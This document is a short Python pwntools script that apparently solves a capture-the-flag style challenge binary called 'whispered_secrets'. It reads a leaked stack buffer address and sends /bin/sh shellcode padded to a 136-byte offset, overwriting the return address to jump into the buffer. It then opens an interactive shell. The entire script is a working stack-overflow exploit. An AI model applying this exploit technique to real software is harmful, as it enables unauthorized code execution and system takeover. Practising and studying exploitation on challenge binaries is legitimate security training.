#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./whispered_secrets', checksec=False)
context.arch = 'amd64'
context.os = 'linux'
context.gdb_binary = 'pwndbg'
context.terminal = ["ptyxis" ,"--"]

OFFSET_TO_RIP = 128+8

p = process(elf.path)

# gdb.attach(p)

leak_line = p.recvline_contains(b"secret:")
buf_addr = int(leak_line.split(b"secret: ")[1].strip(), 16)
log.info(f"buf = {buf_addr:#x}")

shellcode = asm(shellcraft.sh())

payload = flat(
    shellcode,
    b"A" * (OFFSET_TO_RIP - len(shellcode)),
    p64(buf_addr),
)
p.sendafter(b"secret:\n", payload)
p.interactive()